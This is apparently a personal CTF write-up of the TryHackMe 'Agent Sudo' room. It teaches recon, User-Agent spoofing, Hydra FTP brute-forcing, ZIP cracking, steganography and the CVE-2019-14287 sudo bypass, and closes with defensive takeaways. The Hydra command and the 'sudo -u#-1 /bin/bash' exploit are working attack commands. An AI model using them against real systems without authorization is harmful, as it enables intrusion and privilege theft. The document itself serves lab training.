
# TryHackMe: Agent Sudo

| Field | Value |
|---|---|
| Room | https://tryhackme.com/room/agentsudoctf |
| Difficulty | Easy |
| Topics | Network reconnaissance, HTTP User-Agent manipulation, FTP brute-forcing, steganography, ZIP password cracking, Base64 decoding, SSH, OSINT, Linux privilege escalation, CVE-2019-14287 |
| Platform used | Kali Linux (AttackBox or VPN) |
| Goal | Discover the hidden server information, obtain SSH access as another agent, capture the user flag, and exploit a sudo vulnerability to obtain root access |

> Spoiler policy: this writeup documents the methodology, commands, and technical concepts without publishing instance-specific flags, IP addresses, or recovered passwords.

## 1. Learning objectives

- Identify exposed services using Nmap.
- Understand HTTP User-Agent headers and how servers can use them to control access.
- Manipulate HTTP requests using curl or Burp Suite.
- Perform FTP password auditing using Hydra.
- Understand file carving and embedded archives using Binwalk.
- Crack password-protected ZIP archives using John the Ripper.
- Decode Base64-encoded information.
- Extract hidden information from images using Steghide.
- Establish remote access using SSH.
- Perform basic OSINT using reverse image search.
- Identify vulnerable sudo configurations.
- Understand and exploit CVE-2019-14287 in an authorized lab environment.

## 2. Setup

Deploy the machine from the room page and connect through the AttackBox or your own VPN connection.

Once the machine is running, obtain its target IP address.

```bash
export IP=<TARGET_IP>
```

Check your VPN connection:

```bash
ip -4 addr show tun0
```

The `tun0` interface is normally used for the TryHackMe VPN connection.

### Tools used

| Tool | Why it is used |
|---|---|
| `nmap` | Discovers open ports and identifies services |
| `curl` | Sends HTTP requests with customized headers |
| Burp Suite | Intercepts and modifies HTTP requests |
| `hydra` | Performs FTP password auditing |
| `ftp` | Connects to the FTP service and downloads files |
| `binwalk` | Detects and extracts embedded files and archives |
| `zip2john` | Converts protected ZIP archives into John-compatible hashes |
| `john` | Attempts to recover ZIP passwords using wordlists |
| `base64` | Decodes Base64-encoded information |
| `steghide` | Extracts hidden information from supported image formats |
| `ssh` | Establishes remote access to the target |
| `scp` | Transfers files over SSH |
| `sudo` | Executes commands with elevated privileges |
| Reverse image search | Identifies the origin or context of an image |

## 3. Task 2: Reconnaissance and enumeration

### 3.1 Port scanning with Nmap

Start by identifying the services exposed by the target.

```bash
nmap -sV -sC -oN nmap_scan.txt $IP
```

| Flag | Why it is used |
|---|---|
| `-sV` | Detects service versions |
| `-sC` | Executes Nmap's default scripts |
| `-oN` | Saves the scan results in normal text format |

The scan should reveal three important open ports:

| Port | Service | Purpose |
|---|---|---|
| 21 | FTP | File Transfer Protocol |
| 22 | SSH | Secure remote access |
| 80 | HTTP | Web server |

These services represent the main attack surface of the machine.

- FTP may expose files and information.
- SSH provides a potential remote access mechanism.
- HTTP hosts a website containing an important clue.

### 3.2 Inspecting the website

Open the target in your browser:

```text
http://<TARGET_IP>/
```

The homepage contains a message from an agent.

The important instruction is that each agent must use their own codename as the HTTP User-Agent.

This is the first major clue.

### 3.3 Understanding the HTTP User-Agent

The User-Agent is an HTTP request header that identifies the client making a request.

It commonly contains information about:
- Browser type.
- Browser version.
- Operating system.
- Client software.

For example:

```http
GET / HTTP/1.1
Host: <TARGET_IP>
User-Agent: Mozilla/5.0
```

However, HTTP headers are supplied by the client and can be modified.

In this room, the server checks the User-Agent value to determine whether the visitor is authorized to access a hidden page.

This is an example of security through obscurity: access depends on knowing an expected header value rather than proper authentication.

### 3.4 Modifying the User-Agent with curl

Use curl's `-A` option to send a custom User-Agent.

```bash
curl -A "C" http://$IP/
```

| Option | Why it is used |
|---|---|
| `-A` | Sets the HTTP User-Agent header |

The correct agent codename reveals a different server response and redirects the investigation toward a hidden page.

To follow HTTP redirects automatically:

```bash
curl -A "C" -L http://$IP/
```

| Option | Why it is used |
|---|---|
| `-L` | Follows HTTP redirects |

The response reveals information about an agent named Chris and indicates that his password is weak.

This information becomes useful during the next stage.

### 3.5 Using Burp Suite (alternative method)

The same operation can be performed through Burp Suite.

1. Open Burp Suite.
2. Configure your browser to use the Burp proxy.
3. Visit the target website.
4. Intercept the HTTP request.
5. Locate the `User-Agent` header.
6. Replace its value with the candidate codename.
7. Forward the request.
8. Inspect the server response.

Burp Suite is particularly useful when you need to understand exactly how HTTP requests and responses work.

## 4. Task 3: Hash cracking and brute-force

### 4.1 FTP authentication testing with Hydra

The previous web enumeration revealed that Chris uses a weak password.

Since FTP is exposed on port 21, it is worth investigating whether his credentials provide access to the FTP service.

Hydra can test password candidates against FTP authentication.

First, prepare the RockYou wordlist.

If it is compressed:

```bash
sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz
```

Verify that the wordlist exists:

```bash
ls -lh /usr/share/wordlists/rockyou.txt
```

Run Hydra against the authorized lab target:

```bash
hydra -l chris \
-P /usr/share/wordlists/rockyou.txt \
-t 4 -f ftp://$IP
```

| Option | Why it is used |
|---|---|
| `-l` | Specifies one username |
| `-P` | Specifies a password wordlist |
| `-t 4` | Uses four parallel tasks |
| `-f` | Stops after finding a valid credential |
| `ftp://` | Specifies FTP as the target service |

Hydra attempts authentication using the candidate passwords.

Once valid credentials are identified, record the result securely.

### 4.2 Connecting to FTP

Connect to the FTP server:

```bash
ftp $IP
```

Enter the recovered username and password when prompted.

List the available files:

```text
ls -la
```

Download the interesting files:

```text
get <FILE_1>
get <FILE_2>
get <FILE_3>
```

Exit the FTP session:

```text
bye
```

The downloaded files contain clues that lead to the next stage:

- A text note containing instructions for another agent.
- An image containing hidden information.
- Another image containing an embedded archive.

Do not assume that the visible image content represents everything stored inside an image file.

## 5. Task 3: File analysis and steganography

### 5.1 Understanding Binwalk

Binwalk is a tool used to analyze files and identify embedded data.

It is especially useful when a file contains:
- Embedded ZIP archives.
- Compressed files.
- Filesystems.
- Other recognizable binary structures.

A file can have a valid image header while containing an additional archive appended to its data.

This is known as file embedding or appended-file hiding.

### 5.2 Analyzing the suspicious PNG

Start by identifying the file type:

```bash
file cutie.png
```

Then inspect its embedded content:

```bash
binwalk cutie.png
```

The output reveals that the image contains an embedded ZIP archive.

This is important because simply opening the PNG in an image viewer would not necessarily reveal the additional content.

### 5.3 Extracting embedded files

Use Binwalk's extraction option:

```bash
binwalk -e cutie.png
```

| Option | Why it is used |
|---|---|
| `-e` | Attempts to extract recognized embedded files |

List the extracted directory:

```bash
ls -la
```

Investigate the resulting files.

An embedded password-protected ZIP archive should be present.

### 5.4 Understanding ZIP password protection

A ZIP archive can contain files protected by a password.

Without the correct password, the archive contents cannot normally be extracted.

John the Ripper can be used to audit password-protected archives by testing candidate passwords against extracted password-verification data.

### 5.5 Extracting a ZIP hash with zip2john

Use `zip2john` to convert the protected archive into a format that John can process.

```bash
zip2john <ARCHIVE>.zip > zip_hash.txt
```

| Part | Why it is used |
|---|---|
| `zip2john` | Extracts password-verification information from the ZIP archive |
| `<ARCHIVE>.zip` | Input protected archive |
| `>` | Redirects the output |
| `zip_hash.txt` | Stores the generated hash |

### 5.6 Cracking the ZIP password with John

Use the RockYou wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt
```

| Option | Why it is used |
|---|---|
| `--wordlist` | Specifies the password candidates |
| `zip_hash.txt` | Contains the extracted ZIP hash |

Display recovered results:

```bash
john --show zip_hash.txt
```

Once the password has been recovered, extract the archive:

```bash
unzip <ARCHIVE>.zip
```

Enter the recovered password when prompted.

The extracted text file contains another important message.

### 5.7 Decoding Base64

The message contains a Base64-encoded string.

Base64 is an encoding scheme that converts binary data into printable ASCII characters.

It is commonly used to represent data in text-based systems.

**Important:** Base64 is not encryption. It does not provide confidentiality or password protection.

Decode the recovered string:

```bash
echo "<BASE64_STRING>" | base64 -d
```

| Command | Why it is used |
|---|---|
| `echo` | Prints the encoded string |
| `\|` | Sends the output to another command |
| `base64 -d` | Decodes Base64 data |

The decoded information provides the passphrase required for the next steganography step.

## 6. Task 3: Extracting hidden information with Steghide

### 6.1 Understanding Steghide

Steghide is a steganography tool that supports embedding and extracting data from formats such as JPEG and BMP images.

Unlike Binwalk, which identifies embedded structures and file signatures, Steghide works with data intentionally hidden using its supported steganographic format.

In this room, the JPEG image contains hidden information protected by a passphrase.

### 6.2 Extracting the hidden message

Use the `steghide extract` command:

```bash
steghide extract -sf cute-alien.jpg
```

| Option | Why it is used |
|---|---|
| `extract` | Selects extraction mode |
| `-sf` | Specifies the steganographic file |

When prompted, enter the passphrase recovered from the previous Base64 decoding step.

If successful, Steghide extracts a hidden text file.

Read the extracted content:

```bash
cat message.txt
```

The message reveals information associated with James, including the credentials required for SSH access.

This completes the credential discovery stage.

### 6.3 Understanding the complete extraction chain

The room combines several techniques:

```text
cutie.png
    |
    v
Binwalk
    |
    v
Embedded ZIP archive
    |
    v
zip2john
    |
    v
John the Ripper
    |
    v
ZIP password
    |
    v
Extract archive
    |
    v
Base64 decoding
    |
    v
Steghide passphrase
    |
    v
Extract hidden message
    |
    v
SSH credentials
```

The important lesson is that each recovered piece of information is required for the next stage.

## 7. Task 4: Initial access through SSH

### 7.1 Understanding SSH authentication

SSH stands for Secure Shell.

It is a cryptographic protocol used to establish secure remote connections.

It normally operates on TCP port 22.

The credentials discovered in the previous stage can now be used to access the target.

### 7.2 Connecting as James

Use the SSH client:

```bash
ssh james@$IP
```

Enter the recovered password when prompted.

Verify the current identity:

```bash
whoami
```

Inspect the current user's information:

```bash
id
```

Check the current directory:

```bash
pwd
```

At this stage, you have obtained an initial shell on the target as James.

### 7.3 Locating the user flag

Inspect the current directory:

```bash
ls -la
```

Read the user flag:

```bash
cat user.txt
```

This completes the user-level objective.

However, the current account does not automatically have root privileges.

The next stage is local privilege escalation.

## 8. Task 4: OSINT investigation

### 8.1 Discovering the alien autopsy image

During the investigation, another image is present on the target system.

The room asks you to identify the historical incident associated with this photograph.

This is an OSINT task.

OSINT stands for Open-Source Intelligence.

It involves collecting and analyzing information from publicly accessible sources.

### 8.2 Transferring the image using SCP

SCP (Secure Copy Protocol) allows files to be transferred between systems over SSH.

From your Kali machine, download the image:

```bash
scp james@$IP:/home/james/Alien_autospy.jpg .
```

The final `.` means that the file is saved in the current local directory.

Verify the downloaded file:

```bash
file Alien_autospy.jpg
```

### 8.3 Reverse image search

Upload the image to a reverse image search service.

Possible services include:
- Google Lens.
- Bing Visual Search.
- TinEye.

Compare the returned results with reliable historical and documentary sources.

The objective is to identify the incident associated with the photograph rather than simply searching for the image's filename.

This demonstrates how publicly available images can reveal historical information and how OSINT can complement technical penetration testing.

## 9. Task 5: Privilege escalation

### 9.1 Enumerating sudo permissions

Once inside the machine as James, investigate the commands that the current user can execute with elevated privileges.

```bash
sudo -l
```

This command lists the sudo permissions assigned to the current user.

The interesting configuration is:

```text
(ALL, !root) /bin/bash
```

Understanding this output is essential.

| Component | Meaning |
|---|---|
| `ALL` | The command can be executed as different target users |
| `!root` | Root is explicitly excluded |
| `/bin/bash` | The permitted command is Bash |

At first glance, this configuration appears to prevent root access.

However, the installed sudo version contains a vulnerability that can bypass this restriction.

### 9.2 Understanding CVE-2019-14287

CVE-2019-14287 is a vulnerability affecting certain sudo versions before 1.8.28.

The vulnerability involves how sudo handles the special user ID value `-1` when processing a command's target user.

Under the affected conditions, specifying UID `-1` can bypass a Runas restriction that explicitly excludes root.

The vulnerability is particularly relevant when sudoers rules contain restrictions such as:

```text
(ALL, !root) /bin/bash
```

The important distinction is that the problem is not simply that Bash is available through sudo.

The vulnerability is in sudo's handling of the specified target UID.

### 9.3 Checking the installed sudo version

Check the installed version:

```bash
sudo --version
```

The affected versions should be investigated against the CVE description and the installed system configuration.

Official vulnerability reference:

https://nvd.nist.gov/vuln/detail/CVE-2019-14287

### 9.4 Exploiting the sudo vulnerability

In the authorized TryHackMe environment, execute:

```bash
sudo -u#-1 /bin/bash
```

| Component | Meaning |
|---|---|
| `sudo` | Executes a command with elevated privileges |
| `-u` | Specifies the target user |
| `#-1` | Specifies the special numeric user ID |
| `/bin/bash` | Launches the Bash shell |

Because of the vulnerability, the intended restriction can be bypassed and the command executes with root privileges.

Verify the result:

```bash
whoami
```

Expected output:

```text
root
```

Check the user ID:

```bash
id
```

A successful escalation should show UID 0.

### 9.5 Retrieving the root flag

Once root access is obtained:

```bash
cd /root
ls -la
```

Read the root flag:

```bash
cat /root/root.txt
```

The root file also contains a message that reveals the identity of Agent R.

This completes the room.

## 10. Attack chain summary

The complete attack demonstrates how information gathering, credential attacks, steganography, and a local privilege escalation vulnerability can be combined.

```text
                 Initial Reconnaissance
                          |
                          v
                      Nmap Scan
                          |
                          v
                  FTP / SSH / HTTP
                          |
                          v
                  Website Inspection
                          |
                          v
                 User-Agent Manipulation
                          |
                          v
                  Hidden Web Information
                          |
                          v
                 Username Identification
                          |
                          v
                  Hydra FTP Attack
                          |
                          v
                   FTP File Access
                          |
                          v
                  Downloaded Files
                          |
                          v
                  Binwalk Analysis
                          |
                          v
                 Embedded ZIP Archive
                          |
                          v
                    zip2john
                          |
                          v
                 John the Ripper
                          |
                          v
                   ZIP Extraction
                          |
                          v
                   Base64 Decoding
                          |
                          v
                   Steghide Extraction
                          |
                          v
                 SSH Credentials
                          |
                          v
                    SSH as James
                          |
                          v
                    User Flag
                          |
                          v
                    sudo -l
                          |
                          v
                  CVE-2019-14287
                          |
                          v
                     Root Shell
                          |
                          v
                     Root Flag
```

## 11. Defensive takeaways

| Weakness | Defensive action |
|---|---|
| Access controlled by User-Agent | Never use client-controlled HTTP headers as an authentication mechanism |
| Weak FTP passwords | Enforce strong authentication and disable unnecessary FTP access |
| Exposed FTP files | Restrict access to sensitive files and disable anonymous access where unnecessary |
| Hidden sensitive information | Treat publicly accessible media files as potential information disclosure sources |
| Weak ZIP passwords | Use strong, unique passwords and secure file-sharing mechanisms |
| Base64 mistaken for encryption | Never use encoding as a substitute for cryptographic protection |
| Exposed SSH credentials | Protect credentials and rotate them if exposed |
| Vulnerable sudo version | Keep sudo updated and apply security patches |
| Dangerous sudo restrictions | Review Runas rules and avoid relying on vulnerable versions for access control |

## 12. Key concepts to remember

| Concept | Definition |
|---|---|
| Reconnaissance | Collecting information about a target before exploitation |
| User-Agent | HTTP header identifying the client making a request |
| Header manipulation | Modifying HTTP request headers to influence server behavior |
| FTP | Protocol used for transferring files |
| Brute-forcing | Testing candidate credentials systematically |
| Binwalk | Tool for identifying and extracting embedded files |
| ZIP hash | Password-verification data extracted from a protected archive |
| John the Ripper | Password auditing and recovery tool |
| Base64 | Encoding scheme used to represent binary data as printable text |
| Steganography | Hiding information inside another file or medium |
| Steghide | Tool for embedding and extracting hidden data |
| SSH | Secure remote access protocol |
| OSINT | Intelligence gathering using publicly accessible information |
| sudo | Mechanism for executing commands with elevated privileges |
| CVE | Common Vulnerabilities and Exposures identifier |
| CVE-2019-14287 | Sudo vulnerability involving improper handling of UID -1 |
| Privilege escalation | Obtaining privileges beyond the current user's permissions |

## 13. Final lessons

Agent Sudo demonstrates how several security weaknesses can be chained together to compromise a Linux system.

The most important lessons are:

1. HTTP headers are controlled by clients and should never be trusted as authentication mechanisms.
2. Weak FTP credentials can expose sensitive files and additional information.
3. Binwalk can identify embedded archives that are not visible when opening an image normally.
4. ZIP password auditing and Base64 decoding can reveal information needed for further exploitation.
5. Steganography can conceal sensitive credentials inside ordinary-looking images.
6. OSINT can provide useful information beyond the technical attack surface.
7. Sudo configurations must be reviewed carefully, especially when they contain restrictions involving user identities.
8. Keeping privileged system software updated is essential to prevent known vulnerabilities such as CVE-2019-14287.

The most important takeaway is that a successful penetration test often involves multiple stages rather than a single vulnerability.

Agent Sudo combines reconnaissance, HTTP manipulation, credential recovery, steganography, OSINT, and privilege escalation into one complete attack chain.

---

<div align="center">

**Learn. Practice. Document.**

*ZIAD Z.*

</div>